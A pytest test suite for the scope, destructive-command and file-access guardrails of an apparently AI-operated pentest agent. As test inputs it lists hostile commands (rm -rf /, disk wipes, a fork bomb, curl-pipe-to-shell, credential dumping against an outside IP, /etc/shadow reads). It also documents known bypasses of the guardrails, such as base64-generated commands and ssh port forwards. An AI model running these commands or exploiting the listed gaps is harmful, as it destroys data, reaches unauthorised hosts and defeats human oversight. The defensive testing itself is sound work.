mount -t nfs 8.8.8.8:/x /mnt
git clone git@8.8.8.8:x/y.git
git ls-remote 8.8.8.8:x
sshfs user@8.8.8.8:/ /mnt
sshfs 8.8.8.8:/ /mnt
vncviewer 8.8.8.8::5900
secretsdump.py a:b@8.8.8.8
python3 /usr/share/doc/python3-impacket/examples/psexec.py a@8.8.8.8
ettercap -T -M arp /8.8.8.8// //172.30.0.5/
remmina /v:8.8.8.8
"""), "network program missing from cmdscan.NET_PROGS (rsync, mount, git, sshfs, vncviewer, impacket *.py, ettercap, "
          "remmina) and _extract_plain does not read host:path / user@host / /v:host forms")
    + _bugs(lines(r"""
mysql -h8.8.8.8 -uroot
psql -h8.8.8.8 -U postgres
redis-cli -h8.8.8.8
mongosh --host8.8.8.8
"""), "attached short-option value (-h8.8.8.8) starts with '-', so _extract_plain skips it; mysql/psql/redis-cli "
          "are not in NET_PROGS")
    + _bugs(lines(r"""
ssh -L 8080:8.8.8.8:80 user@172.30.0.5
ssh -R 9000:8.8.8.8:80 user@172.30.0.5
ssh -L 8080:172.30.0.1:80 user@172.30.0.5
"""), "ssh -L/-R forward specs name a second host that is never checked (can reach the excluded gateway or the "
          "internet through an in-scope jump host)", "med")
    + _bugs(lines(r"""
wget -r --span-hosts http://172.30.0.5/
wget -r -H http://172.30.0.5/
"""), "explicit instruction to leave the authorised host", "low")
)


@pytest.mark.parametrize("cmd", BYPASS_BUGS)
def test_bypass_known_gaps(lab, cmd):
    outcome, _ = lab.gate(cmd)
    assert outcome in ("CONFIRM", "HARD")


@pytest.mark.parametrize("cmd", [
    "nmap $(cat t)", "nmap `cat t`", "nmap $T", "curl \"$URL\"", "nmap -iL /dev/stdin", "nmap -iRnd",
    "nmap -iL=targets", "masscan --includefile x", "curl -K -", "echo 8.8.8.8 | xargs nmap",
    "nmap $'\\x38.8.8.8'", "nmap {8.8.8.8,172.30.0.5}", "alias n=nmap; n 8.8.8.8",
])
def test_dynamic_targets_fail_closed(lab, cmd):
    outcome, _ = lab.gate(cmd)
    assert outcome in ("CONFIRM", "HARD")


def test_unbalanced_quotes_fail_closed_for_out_of_scope(lab):
    for cmd in ("nmap 8.8.8.8 'abc", 'curl "http://8.8.8.8', "nmap 'x ; nmap 8.8.8.8", "nmap 8.8.8.8 \"",
                "nmap 8.8.8.8\x00", "nm\x00ap 8.8.8.8"):
        outcome, _ = lab.gate(cmd)
        assert outcome in ("CONFIRM", "HARD"), cmd


def test_multiline_and_heredoc_forms(lab):
    cases = ["nmap 172.30.0.5\nnmap 8.8.8.8", "cat <<EOF\nhello\nEOF\nnmap 8.8.8.8", "sh <<EOF\nnmap 8.8.8.8\nEOF",
             "sh <<'EOF'\nn''map 8.8.8.8\nEOF", "nmap 172.30.0.5 \\\n 8.8.8.8", "nm\\\nap 8.8.8.8",
             "nmap 172.30.0.5\rnmap 8.8.8.8", "nmap 172.30.0.5\x0bnmap 8.8.8.8"]
    for cmd in cases:
        outcome, _ = lab.gate(cmd)
        assert outcome in ("CONFIRM", "HARD"), repr(cmd)


# ---- scope.Scope direct (injected resolver, no DNS)
NEVER_IN_SCOPE = [
    "８.８.８.８", "１７２.３０.０.５", "172。30。0。5", "8。8。8。8", "8.8​.8.8", "172.30.0.5​",
    "::ffff:8.8.8.8", "::ffff:808:808", "::ffff:172.30.0.5", "[::ffff:8.8.8.8]", "http://[::ffff:8.8.8.8]/",
    "fe80::1%eth0", "fe80::1%25eth0", "172.30.0.0/23", "172.30.0.0/16", "0.0.0.0/0", "0/0", "::/0",
    "172.30.0.2-256", "172.30.0.200-5", "172.30.0-1.5", "172.30.0.*", "172.30.*.5", "172.30-31.0.5",
    "172.30.0.1,2,3", "172.30.0.5,8.8.8.8", "172.30.0.5 8.8.8.8", "172.30.0.5;8.8.8.8", "172.30.0.5,172.31.0.5",
    "http://%31%37%32.30.0.5/", "http://172.30.0.5%2e/", "http://172.30.0.5:80@8.8.8.8/",
    "http://172.30.0.5@8.8.8.8/", "http://juice.lab.local@8.8.8.8", "juice.lab.local@8.8.8.8",
    "172.30.0.5#@8.8.8.8", "172.30.0.5?x@8.8.8.8", "//8.8.8.8/172.30.0.5", "juice.lab.local.evil.com",
    "evil-juice.lab.local", "172.30.0.5.", "172.30.0.5\x00", "0xac1e0005", "2886729733", "0254.036.0.5",
    "172.30.5", "172.036.0.5", "[::1]", "::1", "http://[::1]:80/", "localhost", "127.0.0.1", "169.254.169.254",
    "8.8.8.8", "8.8.8.8/32", "8.8.8.0-255", "example.com", "example.com.", "HTTP://EXAMPLE.COM/",
    "", "@", "http://", "http:///172.30.0.5", "//172.30.0.5", "/",
]


@pytest.mark.parametrize("target", NEVER_IN_SCOPE)
def test_scope_never_authorises(target):
    d = Scope(SCOPE_DATA, make_resolver()).check_target(target)
    assert not d.in_scope, (target, d.reason)


@pytest.mark.parametrize("target", [
    "172.30.0.5", "172.30.0.5:80", "172.30.0.5:80/x", "http://172.30.0.5:80", "HTTP://172.30.0.5/",
    "ftp://172.30.0.5:2121", "172.30.0.5/32", "172.30.0.2-254", "172.30.0.2-255", " 172.30.0.5 ", "172.30.0.5\n",
    "juice.lab.local", "JUICE.LAB.LOCAL", "juice.lab.local.", "a.juice.lab.local", "juice.lab.local:3000",
    "http://8.8.8.8@juice.lab.local",
])
def test_scope_accepts_legitimate_forms(target):
    assert Scope(SCOPE_DATA, make_resolver()).check_target(target).in_scope


@pytest.mark.parametrize("target", ["172.30.0.1", "172.30.0.1/32", "172.30.0.0/24", "172.30.0.0/25", "172.30.0.0/31",
                                    "172.30.0.5/0", "172.30.0.1-1", "172.30.0.0-255", "172.30.0.1-5"])
def test_excluded_gateway_is_hard_excluded(target):
    d = Scope(SCOPE_DATA, make_resolver()).check_target(target)
    assert d.excluded and not d.in_scope


def test_excluded_via_dns_name():
    sc = Scope(SCOPE_DATA, make_resolver({"juice.lab.local": ["172.30.0.1"]}))
    d = sc.check_target("juice.lab.local")
    assert d.excluded and not d.in_scope
    sc = Scope(SCOPE_DATA, make_resolver({"x.example": ["172.30.0.12", "172.30.0.1"]}))
    assert sc.check_target("x.example").excluded


@pytest.mark.parametrize("ip", ["127.0.0.1", "169.254.169.254", "192.168.1.5", "10.0.0.5", "::1", "fe80::1",
                                "0.0.0.0", "100.64.0.1", "::ffff:7f00:1"])
def test_lab_domain_resolving_off_lab_non_global_is_not_in_scope(ip):
    sc = Scope(SCOPE_DATA, make_resolver({"juice.lab.local": [ip]}))
    assert not sc.check_target("juice.lab.local").in_scope


@pytest.mark.parametrize("ip", ["8.8.8.8", "2606:4700::1111", "::ffff:8.8.8.8"])
def test_lab_domain_resolving_public_is_not_in_scope(ip):
    sc = Scope(SCOPE_DATA, make_resolver({"juice.lab.local": [ip]}))
    assert not sc.check_target("juice.lab.local").in_scope


def test_lab_domain_mixed_answers_not_in_scope():
    sc = Scope(SCOPE_DATA, make_resolver({"juice.lab.local": ["172.30.0.12", "8.8.8.8"]}))
    assert not sc.check_target("juice.lab.local").in_scope


def test_non_lab_name_resolving_to_mapped_ipv6_fails_closed():
    sc = Scope(SCOPE_DATA, make_resolver({"x.example": ["::ffff:172.30.0.5"]}))
    assert not sc.check_target("x.example").in_scope


def test_unresolvable_non_lab_name_is_out_of_scope():
    assert not Scope(SCOPE_DATA, make_resolver({})).check_target("nonexistent.example").in_scope


def test_resolver_exception_fails_closed():
    def boom(h):
        raise RuntimeError("resolver crashed")
    assert not Scope(SCOPE_DATA, boom).check_target("x.example").in_scope


def test_check_target_does_not_raise_on_bad_ipv6_url():
    Scope(SCOPE_DATA, make_resolver()).check_target("http://[::1")


def test_run_returns_blocked_result_on_bad_ipv6_url(lab):
    res = lab.mk(KaliShell).run(command="curl http://[::1")
    assert res.blocked or not res.ok


# ---- scope.yaml edge cases
def test_scope_empty_and_missing_keys_authorise_nothing():
    for data in ({}, {"authorized_targets": None}, {"authorized_targets": {}}, {"engagement": "x"}):
        sc = Scope(data, make_resolver())
        assert not sc.active_scanning
        for t in ("172.30.0.5", "juice.lab.local", "8.8.8.8", "fd00::5"):
            assert not sc.check_target(t).in_scope


@pytest.mark.parametrize("data", [{"authorized_targets": {"cidrs": None}}, {"authorized_targets": {"domains": None}}])
def test_scope_null_lists_do_not_crash(data):
    Scope(data, make_resolver())


def test_scope_bad_cidr_is_rejected_loudly():
    with pytest.raises(ValueError):
        Scope({"authorized_targets": {"cidrs": ["not-a-cidr"]}}, make_resolver())


def test_scope_ipv6_cidr():
    sc = Scope({"authorized_targets": {"cidrs": ["fd00::/64"]}}, make_resolver())
    assert sc.check_target("fd00::5").in_scope
    assert not sc.check_target("fd00::/48").in_scope
    assert not sc.check_target("fd01::5").in_scope
    assert not sc.check_target("172.30.0.5").in_scope


def test_scope_host_bits_set_in_cidr_and_single_ip_entry():
    sc = Scope({"authorized_targets": {"cidrs": ["172.30.0.5/24", "10.1.1.1"]}}, make_resolver())
    assert sc.check_target("172.30.0.200").in_scope
    assert sc.check_target("10.1.1.1").in_scope and not sc.check_target("10.1.1.2").in_scope


def test_scope_excluded_inside_range_via_range_covering_it():
    sc = Scope(SCOPE_DATA, make_resolver())
    assert sc.excluded_overlaps("172.30.0.0/24") == ["172.30.0.1"]
    assert sc.excluded_overlaps("172.30.0.1-5") == ["172.30.0.1"]
    assert sc.excluded_overlaps("172.30.0.2-5") is None


def test_scope_excluded_domain_and_garbage_entries():
    sc = Scope({"authorized_targets": {"cidrs": ["172.30.0.0/24"], "domains": ["lab.local"]},
                "excluded": ["admin.lab.local", "bad host!"]},
               make_resolver({"admin.lab.local": ["172.30.0.9"], "x.lab.local": ["172.30.0.9"]}))
    assert sc.check_target("admin.lab.local").excluded
    assert sc.check_target("x.lab.local").in_scope


@pytest.mark.parametrize("entry", ["*.lab.local", ".lab.local"])
def test_scope_wildcard_domain_entries_work_or_are_rejected(entry):
    sc = Scope({"authorized_targets": {"domains": [entry]}}, make_resolver())
    assert sc.check_target("a.lab.local").in_scope


def test_scope_domain_entry_case_and_trailing_dot_normalised():
    for entry in ("LAB.LOCAL", "lab.local."):
        assert Scope({"authorized_targets": {"domains": [entry]}}, make_resolver()).check_target("a.lab.local").in_scope


def test_scope_user_at_host():
    assert Scope(SCOPE_DATA, make_resolver()).check_target("root@172.30.0.12").in_scope


def test_extract_host_forms():
    assert extract_host("http://172.30.0.5:80/x") == "172.30.0.5"
    assert extract_host("172.30.0.5:80") == "172.30.0.5"
    assert extract_host("172.30.0.0/24") == "172.30.0.0/24"
    assert extract_host("http://u:p@8.8.8.8/") == "8.8.8.8"
    assert extract_host("HTTP://Example.COM:8080/a") == "example.com"


def test_scope_yaml_on_disk_matches_expectations():
    data = yaml.safe_load((ROOT / "scope.yaml").read_text())
    sc = Scope(data, make_resolver())
    assert sc.active_scanning
    assert {"destructive", "out_of_scope", "exploit"} <= sc.require_confirmation_for
    assert sc.check_target("172.30.0.12").in_scope
    assert sc.check_target("172.30.0.1").excluded


# ---- structured tools (nmap_scan / whatweb / ffuf / nikto): decisions on their planned targets
def _decisions(lab, cls, **kw):
    plan = lab.mk(cls).plan(kw)
    return plan, [lab.scope.check_target(t) for t in plan.targets]


@pytest.mark.parametrize("target", ["8.8.8.8", "8.8.8.8:80", "http://8.8.8.8/", "http://172.30.0.5@8.8.8.8/",
                                    "http://172.30.0.5:80@8.8.8.8/", "172.30.0.0/23", "10.0.0.0/8", "example.com",
                                    "::ffff:8.8.8.8", "2606:4700::1111", "172.30.0.5-255.255.255.255", "172.30.0.1"])
def test_nmap_scan_out_of_scope_targets_are_not_in_scope(lab, target):
    try:
        plan, ds = _decisions(lab, NmapScan, target=target)
    except ToolError:
        return                                                    # rejected up front: fine
    assert ds and not all(d.in_scope or (d.excluded and d.target in plan.excluded_ok) for d in ds), target


@pytest.mark.parametrize("target", ["172.30.0.5 8.8.8.8", "172.30.0.5,8.8.8.8", "-sV", "--script=x", "172.30.0.5;id",
                                    "$(id)", "`id`", "172.30.0.5|id", "", "  ", "172.30.0.5/../x?", "172.030.0.5",
                                    "0xac1e0005", "2886729733", "172.30.0.*"])
def test_nmap_scan_rejects_malformed_targets(lab, target):
    with pytest.raises(ToolError):
        lab.mk(NmapScan).plan({"target": target})


def test_nmap_scan_subnet_auto_excludes_gateway_and_runs(lab):
    res = lab.mk(NmapScan).run(target="172.30.0.0/24")
    assert lab.calls, res.summary
    assert "--exclude 172.30.0.1" in lab.calls[0][-1] or any("--exclude 172.30.0.1" in str(a) for a in lab.calls[0])


def test_nmap_scan_gateway_alone_blocked(lab):
    res = lab.mk(NmapScan).run(target="172.30.0.1")
    assert res.blocked and not lab.calls


@pytest.mark.parametrize("ports", ["80;id", "80 -iL x", "$(id)", "x", "80,$(id)", "80 90"])
def test_nmap_scan_rejects_bad_ports(lab, ports):
    with pytest.raises(ToolError):
        lab.mk(NmapScan).plan({"target": "172.30.0.5", "ports": ports})


@pytest.mark.parametrize("cls", [Whatweb, Ffuf, Nikto])
@pytest.mark.parametrize("target", ["http://8.8.8.8/", "8.8.8.8", "http://172.30.0.5@8.8.8.8/", "http://8.8.8.8#172.30.0.5",
                                    "http://[2606:4700::1111]/", "http://example.com/", "http://172.30.0.1/"])
def test_web_tools_out_of_scope_not_authorised(lab, cls, target):
    plan, ds = _decisions(lab, cls, target=target)
    assert ds and not any(d.in_scope for d in ds), (cls.name, target)


@pytest.mark.parametrize("cls", [Whatweb, Ffuf, Nikto])
@pytest.mark.parametrize(
    "target",
    [
        "-oN x",
        "http://172.30.0.5 http://8.8.8.8",
        "http://172.30.0.5;id",
        "$(id)",
        "http://172.30.0.5/`id`",
        "http://１７２.３０.０.５/",
        "172.30.0.5\x00",
        "0xac1e0005",
        "http://172.036.0.5/",
    ],
)
def test_web_tools_reject_bad_targets(lab, cls, target):
    with pytest.raises(ToolError):
        lab.mk(cls).plan({"target": target})


@pytest.mark.parametrize("kw", [{"wordlist": "-w x"}, {"wordlist": "--help"}, {"match_codes": "200;id"},
                                {"match_codes": "200 -x http://8.8.8.8"}, {"match_codes": "$(id)"}])
def test_ffuf_rejects_option_injection(lab, kw):
    with pytest.raises(ToolError):
        lab.mk(Ffuf).plan({"target": "http://172.30.0.5", **kw})


def test_ffuf_wordlist_is_quoted(lab):
    plan = lab.mk(Ffuf).plan({"target": "http://172.30.0.5", "wordlist": "/tmp/a b;id"})
    assert "'/tmp/a b;id'" in plan.command


@pytest.mark.parametrize("q", ["apache -m 1", "apache --update", "x -x 5", "vsftpd --www"])
def test_searchsploit_tool_rejects_option_tokens(lab, q):
    with pytest.raises(ToolError):
        lab.mk(SearchExploit).plan({"query": q})


# ================================================================================================
# 3. RARE: robustness of the parsers
# ================================================================================================
@pytest.mark.parametrize("cmd", ["", " ", "\n", ";", ";;;", "()", "&&", "| |", ">", "\x00", "\t"])
def test_degenerate_commands_never_crash_and_never_run_targets(lab, cmd):
    res = lab.mk(KaliShell).run(command=cmd)
    assert res is not None


def test_big_command_with_target_at_end_is_still_checked(lab):
    outcome, _ = lab.gate("echo " + "a " * 50000 + "; nmap 8.8.8.8")
    assert outcome in ("CONFIRM", "HARD")


@pytest.mark.parametrize("cmd", [";" * 100000, "(" * 50000, "'" * 100000, "$(" * 3000, "bash -c '" * 30])
def test_pathological_punctuation_is_fast(lab, cmd):
    t = time.monotonic()
    lab.mk(KaliShell).plan({"command": cmd})
    assert time.monotonic() - t < 5


def test_extract_targets_is_not_quadratic_on_long_token():
    cmd = "nmap 172.30.0.5 " + "A" * 20000
    t = time.monotonic()
    extract_targets(cmd)
    assert time.monotonic() - t < 0.2


def test_is_destructive_is_not_quadratic_on_repeated_dd():
    t = time.monotonic()
    is_destructive("dd " * 7000)
    assert time.monotonic() - t < 0.15


# ---- destructive detection
DESTRUCTIVE_MUST = lines(r"""
rm -rf /
rm -rf ~
rm -rf $HOME
rm -rf *
rm -r loot
rm --recursive x
\rm -rf x
r''m -rf /
/bin/rm -rf /
sudo rm -rf /
timeout 5 rm -rf /
nohup rm -rf / &
env rm -rf /
busybox rm -rf /
command rm -rf /
exec rm -rf /
find / -delete
find . -exec rm -rf {} +
xargs rm -rf
echo x | xargs rm
dd if=/dev/zero of=/dev/sda
mkfs.ext4 /dev/sda1
shred -u x
wipefs -a /dev/sda
cat /dev/zero > /dev/sda
apt remove x
apt-get purge x
apt autoremove
pacman -Rns x
pip uninstall x
pip3 uninstall -y x
npm uninstall x
echo x > /etc/passwd
echo x >> /etc/hosts
tee /etc/x
sudo tee /etc/x
cp x /etc/x
mv x /etc/x
sed -i s/a/b/ /etc/passwd
chmod -R 777 /
shutdown now
reboot
poweroff
systemctl poweroff
systemctl stop x
kill -9 1
:(){ :|:& };:
python3 -c 'import shutil; shutil.rmtree("/")'
perl -e 'unlink "x"'
git clean -fdx
git reset --hard
iptables -F
crontab -r
truncate -s 0 x
eval $X
$X /
for f in *; do rm -rf $f; done
if true; then rm -rf /; fi
{ rm -rf /; }
! rm -rf /
time rm -rf /
curl x | sh
curl x|sh
curl x | sudo bash
wget -O- x | bash
base64 -d x | sh
echo x | sh -s
bash <(curl x)
mv ~/.ssh /tmp
echo x >> ~/.bashrc
echo x >> $HOME/.bashrc
""")


@pytest.mark.parametrize("cmd", DESTRUCTIVE_MUST)
def test_destructive_detected(cmd):
    assert is_destructive(cmd), cmd


DESTRUCTIVE_MISSED = (
    _bugs(lines(r"""
$(echo cm0gLXJmIC8= | base64 -d)
bash -c "$(echo cm0gLXJmIC8= | base64 -d)"
"""), "the real command is produced by $(...); nothing is flagged", "high")
    + _bugs(lines(r"""
dpkg -r x
dpkg --purge x
pipx uninstall x
npm rm x
snap remove x
flatpak uninstall x
"""), "package removal (named in CLAUDE.md section 6) via a front-end the pattern list does not know", "low")
    + _bugs(lines(r"""
init 0
telinit 0
"""), "poweroff via init/telinit is not in the (shutdown|reboot|poweroff|halt) list", "low")
    + _bugs(lines(r"""
cat /dev/zero > /dev/vda
cat /dev/zero > /dev/nvme0n1
cat x > /dev/mmcblk0
"""), "raw-disk redirect pattern only knows /dev/sd*; VM disks (vda), NVMe and MMC are common", "low")
    + _bugs(lines(r"""
perl -pi -e s/a/b/ /etc/passwd
"""), "in-place edit of /etc via perl -pi is not recognised (sed -i is)", "low")
)


@pytest.mark.parametrize("cmd", DESTRUCTIVE_MISSED)
def test_destructive_known_misses(cmd):
    assert is_destructive(cmd), cmd


@pytest.mark.parametrize("cmd", lines(r"""
ls -la /tmp
cat /etc/passwd
grep -rn password /tmp/loot
echo test > /tmp/x
echo hello >> notes.txt
tar czf loot.tar.gz loot/
nmap -sV 172.30.0.12 -oN scan.txt
curl -s http://172.30.0.12/ | jq .
curl -s http://172.30.0.12/ | grep -i form
cp exploit.py /tmp/
chmod +x x.sh
chmod 600 id_rsa
mv loot.txt /tmp/loot2.txt
git clone https://github.com/x/y
pip install requests
apt install -y seclists
sed -n '1,10p' out.txt
sed 's/foo/bar/g' file.txt > fixed.txt
find /tmp -name "*.txt"
python3 -c "print(1)"
ssh-keygen -f id_rsa -N ''
"""))
def test_everyday_commands_are_not_destructive(cmd):
    assert not is_destructive(cmd), cmd


# ---- netscan unit-level
@pytest.mark.parametrize("cmd,needle", [
    ("nmap 172.30.0.5 8.8.8.8", "8.8.8.8"), ("curl http://[2606:4700::1111]/", "2606:4700::1111"),
    ("ssh root@8.8.8.8", "8.8.8.8"), ("dig @8.8.8.8 x", "8.8.8.8"), ("smbclient //8.8.8.8/share", "8.8.8.8"),
    ("curl 0xac1e0001", "0xac1e0001"), ("nmap 2886729729", "2886729729"), ("nmap 8.8.8", "8.8.8"),
])
def test_extract_targets_finds(cmd, needle):
    assert any(needle in t for t in extract_targets(cmd)), cmd


# ================================================================================================
# 4. host_shell, files, write_deny
# ================================================================================================
@pytest.fixture
def jail(tmp_path):
    """A cfg copy whose read/write roots live in tmp_path (symlinks are created here, never in the repo)."""
    proj = tmp_path / "proj"
    outside = tmp_path / "outside"
    for d in (proj / "data" / "notes", proj / "secret", outside / "sub"):
        d.mkdir(parents=True)
    (outside / "passwd").write_text("root:x:0:0\n")
    (outside / "sub" / "x").write_text("x")
    (proj / "ok.txt").write_text("hello")
    (proj / "secret" / "key").write_text("k")
    (proj / "link_file").symlink_to(outside / "passwd")
    (proj / "link_dir").symlink_to(outside / "sub")
    (proj / "link_secret").symlink_to(proj / "secret")
    (proj / "data" / "notes" / "cfg_link").symlink_to(ROOT / "config.yaml")
    cfg = load_config()
    cfg = copy.deepcopy(cfg)
    f = cfg["tools"]["files"]
    f["read_dirs"] = [str(proj)]
    f["write_dirs"] = [str(proj / "data" / "notes")]
    f["confirm_write_dirs"] = [str(proj)]
    f["deny"] = [str(proj / "secret")]
    cfg["tools"]["kali"]["backend"] = "docker"
    return SimpleNamespace(cfg=cfg, proj=proj, outside=outside)


@pytest.mark.parametrize("rel", ["link_file", "link_dir/x", "link_dir/../passwd", "link_secret/key", "secret/key",
                                 "./secret/../secret/key", "../outside/passwd", "ok.txt/../../outside/passwd"])
def test_check_path_blocks_symlink_and_dotdot_escapes(jail, rel):
    with pytest.raises(ToolError):
        check_path(jail.cfg, str(jail.proj / rel), ["read_dirs"])


def test_check_path_allows_normal_file(jail):
    assert check_path(jail.cfg, str(jail.proj / "ok.txt"), ["read_dirs"]).name == "ok.txt"


@pytest.mark.parametrize("raw", ["", "  ", "\x00", "a\x00b"])
def test_check_path_rejects_empty_and_null(jail, raw):
    with pytest.raises(ToolError):
        check_path(jail.cfg, raw, ["read_dirs"])


@pytest.mark.parametrize("raw", [".env", "./.env", "data/../.env", ".git", ".envrc", "a/.env.bak",
                                 "docker/searxng/.env", "docker/searxng/.env.example", "data/vm", "data/vm/",
                                 "models", "models/../models/x"])
def test_real_cfg_denies_secret_paths(raw):
    cfg = load_config()
    with pytest.raises(ToolError):
        check_path(cfg, raw, ["read_dirs"])


@pytest.mark.parametrize("raw", [".ENV", "docker/searxng/.ENV", "DATA/VM/x", ".GIT/config", "MODELS/x"])
def test_deny_list_is_case_insensitive_safe(raw):
    with pytest.raises(ToolError):
        check_path(load_config(), raw, ["read_dirs"])


@pytest.mark.parametrize("raw", ["plugins/sub/x.py", "plugins/x.py", "plugins/__init__.py", "./config.yaml",
                                 "config.yaml/", "config.yaml/x", "scope.yaml", "pyproject.toml", "uv.lock",
                                 "main.py", "core/x.py", "tools/x.py", "agent/system_prompt.txt", "logs/audit.jsonl",
                                 "docker/x", "data/notes/../../config.yaml", "reports/../config.yaml",
                                 str(ROOT / "config.yaml"), str(ROOT / "scope.yaml"), "plugins/x.yaml.py",
                                 "gui/app.py", "voice/x.py", "memory/x.py", "llm/x.py", "scripts/x.sh"])
def test_write_deny_blocks(raw):
    cfg = load_config()
    p = Path(raw) if os.path.isabs(raw) else ROOT / raw
    assert write_denied(cfg, p), raw


@pytest.mark.parametrize("raw", ["plugins/x.yaml", "plugins/x.yml", "data/notes/a.md", "reports/r.md", "README.md",
                                 "tests/x.py", "finetune/train.py"])
def test_write_deny_allows_intended_files(raw):
    assert not write_denied(load_config(), ROOT / raw)


def test_write_deny_symlink_inside_write_dir_to_config_is_blocked(jail):
    from tools.base import BlockedError
    jail.cfg["tools"]["files"]["confirm_write_dirs"] = [str(jail.proj), str(ROOT)]
    tool = WriteFile(
        jail.cfg, Confirmer(True), Scope(SCOPE_DATA, make_resolver()), AuditLog(str(jail.proj / "a.jsonl"))
    )
    with pytest.raises(BlockedError):
        tool.plan({"path": str(jail.proj / "data" / "notes" / "cfg_link"), "content": "x"})


def test_yaml_plugin_write_needs_confirmation(jail):
    cfg = jail.cfg
    cfg["tools"]["plugins"] = {"dir": str(jail.proj / "plugins")}
    cfg["tools"]["files"]["write_deny"] = []
    (jail.proj / "plugins").mkdir()
    tool = WriteFile(cfg, Confirmer(True), Scope(SCOPE_DATA, make_resolver()), AuditLog(str(jail.proj / "a.jsonl")))
    plan = tool.plan({"path": str(jail.proj / "plugins" / "p.yaml"), "content": "name: x"})
    assert "YAML plugin" in plan.confirm
    plan = tool.plan({"path": str(jail.proj / "plugins" / "p.py"), "content": "x=1"})
    assert "Python plugin" in plan.confirm


def test_config_local_yaml_is_write_denied():
    assert write_denied(load_config(), ROOT / "config.local.yaml")


@pytest.mark.parametrize("raw", ["CONFIG.YAML", "SCOPE.YAML", "TOOLS/x.py", "Core/x.py", "plugins/x.PY"])
def test_write_deny_case_variants(raw):
    assert write_denied(load_config(), ROOT / raw)


# ---- host_shell
@pytest.fixture
def hs(lab):
    return lab.mk(HostShell)


@pytest.mark.parametrize("cmd", ["cat /etc/passwd", "cat -- /etc/passwd", "head -n1 /etc/passwd", "head -1 /etc/passwd",
                                 "head -c5 /etc/passwd", "tail -F /etc/passwd", "tail --follow=name /etc/passwd",
                                 "wc --files0-from=/etc/passwd", "wc --files0-from /etc/passwd", "file -f /etc/passwd",
                                 "file -m /etc/passwd x", "grep a /etc/shadow", "grep -- a /etc/shadow",
                                 "grep -nf /etc/shadow .", "grep -e a -f /etc/shadow", "grep --file=/etc/shadow x",
                                 "ls /proc/1/environ", "cat /proc/self/environ", "cat /dev/stdin", "ls -l /etc",
                                 "cat .env", "cat data/vm/x", "cat data/../data/vm/x", "cat ~/x", "cat ~root", "ls ~",
                                 "cat a;id", "cat a|id", "cat `id`", "cat $(id)", "cat ${HOME}/x", "cat a\\\nb",
                                 "cat <(x)", "cat > x", "ip exec x", "ip netns exec x sh", "ip -b x", "ip -ba x",
                                 "ip --batch=x", "ip -force -batch x", "CAT x", "/bin/cat x", "./cat x", "cat x",
                                 "sh -c id", "ls 'a b", 'ls "', "", "  "])
def test_host_shell_rejects(hs, cmd):
    with pytest.raises(ToolError):
        hs.plan({"command": cmd})


@pytest.mark.parametrize("cmd", ["uname -a", "df -h", "pwd", "whoami", "free -m", "date", "ss -tulpn", "ip addr",
                                 "ls -la", "cat README.md", "head -n 5 config.yaml", "grep -n tools scope.yaml",
                                 "file main.py", "wc -l main.py"])
def test_host_shell_allows_everyday(hs, cmd):
    assert hs.plan({"command": cmd}).argv


@pytest.mark.parametrize("cmd", ["date -f /etc/passwd", "date --file=/etc/passwd", "ss -F /etc/passwd"])
def test_host_shell_date_and_ss_cannot_read_files(hs, cmd):
    with pytest.raises(ToolError):
        hs.plan({"command": cmd})


@pytest.mark.parametrize("cmd", ["grep -d recurse x .", "grep --directories recurse x ."])
def test_host_shell_grep_directories_recurse_keeps_excludes(hs, cmd):
    argv = hs.plan({"command": cmd}).argv
    assert "--exclude-dir=.git" in argv and "--exclude=.env*" in argv


@pytest.mark.parametrize("cmd", ["grep -r x .", "grep -rn x", "grep -R x data", "grep -Ri x .", "grep -ir x .",
                                 "grep --recursive x .", "grep --directories=recurse x ."])
def test_host_shell_grep_recursive_excludes_protected(hs, cmd):
    argv = hs.plan({"command": cmd}).argv
    assert "--exclude-dir=.git" in argv and "--exclude-dir=.venv" in argv and "--exclude=.env*" in argv


def test_host_shell_symlink_escape_blocked(jail, lab):
    t = HostShell(jail.cfg, lab.confirmer, lab.scope, lab.audit)
    for rel in ("link_file", "link_dir/x", "link_dir/../passwd", "link_secret/key"):
        with pytest.raises(ToolError):
            t.plan({"command": f"cat {jail.proj / rel}"})
    assert t.plan({"command": f"cat {jail.proj / 'ok.txt'}"}).argv


def test_host_shell_read_style_args_cannot_smuggle_paths(jail, lab):
    t = HostShell(jail.cfg, lab.confirmer, lab.scope, lab.audit)
    for cmd in (
        f"grep -f {jail.proj / 'link_file'} x",
        f"file -f {jail.proj / 'link_file'}",
        f"wc --files0-from={jail.proj / 'link_file'}",
        f"head {jail.proj / 'ok.txt'} {jail.proj / 'link_file'}",
    ):
        with pytest.raises(ToolError):
            t.plan({"command": cmd})


def test_host_shell_ip_mutating_subcommands_documented(hs):
    """Informational: `ip link set/route add/neigh flush` pass the allow-list (they need privileges to work)."""
    assert hs.plan({"command": "ip link set eth0 down"}).argv


# ================================================================================================
# 5. plugins (YAML command plugins)
# ================================================================================================
def _spec(cmd, params=("x",), **kw):
    spec = {"name": "t_x", "description": "d", "command": cmd, "params": {p: {"description": "p"} for p in params}}
    spec.update(kw)
    return spec


@pytest.mark.parametrize("cmd", [
    ["/bin/bash", "-c", "{x}"], ["bash", "-c", "{x}"], ["env", "-i", "bash", "-c", "{x}"],
    ["busybox", "sh", "-c", "{x}"], ["busybox", "ash", "-c", "{x}"], ["nice", "-n", "5", "bash", "-c", "{x}"],
    ["ionice", "-c3", "bash", "-c", "{x}"], ["stdbuf", "-oL", "bash", "-c", "{x}"],
    ["sudo", "-u", "root", "bash", "-c", "{x}"], ["sudo", "-n", "bash", "-c", "{x}"], ["sudo", "--", "sh"],
    ["timeout", "5", "bash", "-c", "{x}"], ["timeout", "-s", "KILL", "5", "bash"], ["nohup", "sh", "-c", "{x}"],
    ["PYTHON3", "-c", "{x}"], ["SH", "-c", "{x}"], ["python3.11", "-c", "{x}"], ["/usr/bin/env", "bash"],
    ["env", "FOO=1", "bash"], ["FOO=1", "bash", "-c", "{x}"], ["dash", "-c", "{x}"], ["node", "-e", "{x}"],
    ["nodejs", "-e", "{x}"], ["awk", "{x}"], ["gawk", "{x}"], ["xargs", "{x}"], ["eval", "{x}"], ["{x}"],
    ["sudo", "{x}"], ["timeout", "5", "{x}"], ["nice", "{x}"], ["time", "bash"], ["strace", "-o", "/dev/null", "bash"],
    ["unbuffer", "bash"], ["torsocks", "bash"], ["proxychains", "-q", "bash"], ["exec", "bash"], ["command", "bash"],
    ["setsid", "bash"], ["doas", "sh"], ["zsh", "-c", "{x}"], ["ksh", "-c", "{x}"], ["fish", "-c", "{x}"],
])
def test_plugin_validator_rejects_shells_and_interpreters(cmd):
    params = ("x",) if any("{x}" in a for a in cmd) else ()
    with pytest.raises(ValueError):
        validate_spec(_spec(cmd, params), "t")


